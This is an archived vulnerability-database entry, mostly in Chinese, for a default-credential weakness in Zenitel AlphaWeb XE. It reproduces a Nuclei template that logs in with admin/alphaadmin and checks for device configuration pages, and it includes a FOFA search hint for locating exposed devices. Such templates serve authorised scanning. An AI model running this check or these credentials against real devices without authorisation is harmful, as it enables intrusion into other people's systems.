---
title: 'alphaweb-default-login: AlphaWeb XE Default Login'
cve: ''
severity: 高危
type: ''
vendor: ''
product: AlphaWeb XE
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/alphaweb/alphaweb-default-login.yaml
biupoc_url: https://poc.biu.life/ti/jQVSgGcXlMShIKOgTedlMS3FJPm84USSwZiyBrcNPNyvPgA26tAviwFhLm7m9y0zBBZgc3JcWIWl9XPctU9sQA
references:
- https://wiki.zenitel.com/wiki/AlphaWeb
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/alphaweb/alphaweb-default-login.yaml
- https://s4e.io/tools/alphaweb-xe-default-login-scanner
- https://wiki.zenitel.com/wiki/Turbine_Configuration_-_AlphaCom_mode
- https://www.zenitel.com/sites/default/files/A100K10805_AlphaCom_XE_Installation_Configuration.pdf
- https://wiki.zenitel.com/wiki/Linux_Console
- https://wiki.zenitel.com/wiki/AlphaWeb_Custom_Scripts
- https://www.manualslib.com/manual/1104808/Stentofon-Alphacom-Xe.html?page=23
---

# alphaweb-default-login: AlphaWeb XE Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/jQVSgGcXlMShIKOgTedlMS3FJPm84USSwZiyBrcNPNyvPgA26tAviwFhLm7m9y0zBBZgc3JcWIWl9XPctU9sQA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：AlphaWeb XE
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

An AlphaWeb XE default login was discovered.fofa: alphaweb

## PoC

```yaml
id: alphaweb-default-login

info:
  name: AlphaWeb XE Default Login
  author: Lark Lab
  severity: medium
  description: An AlphaWeb XE default login was discovered.
  reference:
    - https://wiki.zenitel.com/wiki/AlphaWeb
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:N/A:N
    cvss-score: 5.8
    cwe-id: CWE-522
  metadata:
    max-request: 1
  tags: default-login,AlphaWeb,vuln

http:
  - raw:
      - |
        GET /php/node_info.php HTTP/1.1
        Host: {{Hostname}}
        Authorization: Basic {{base64(username + ':' + password)}}
        Referer: {{BaseURL}}

    attack: pitchfork
    payloads:
      username:
        - admin
      password:
        - alphaadmin

    matchers-condition: and
    matchers:
      - type: word
        words:
          - "HW Configuration"
          - "SW Configuration"
        condition: and

      - type: status
        status:
          - 200
# digest: 4a0a00473045022000ca1baea4366134463aa9c4c499e6a23149f9258e6e195a09ac6438ed5ca049022100b638296c522741b3f49a688fe281b3f2c9bb75c30004c3855cb6649e031c1de7:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_alphaweb-default-login-alphaweb-xe-default-login.yaml`](../../pocs/2025/2025_alphaweb-default-login-alphaweb-xe-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/alphaweb/alphaweb-default-login.yaml
- https://wiki.zenitel.com/wiki/AlphaWeb
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/alphaweb/alphaweb-default-login.yaml
- https://s4e.io/tools/alphaweb-xe-default-login-scanner
- https://wiki.zenitel.com/wiki/Turbine_Configuration_-_AlphaCom_mode
- https://www.zenitel.com/sites/default/files/A100K10805_AlphaCom_XE_Installation_Configuration.pdf
- https://wiki.zenitel.com/wiki/Linux_Console
- https://wiki.zenitel.com/wiki/AlphaWeb_Custom_Scripts
- https://www.manualslib.com/manual/1104808/Stentofon-Alphacom-Xe.html?page=23
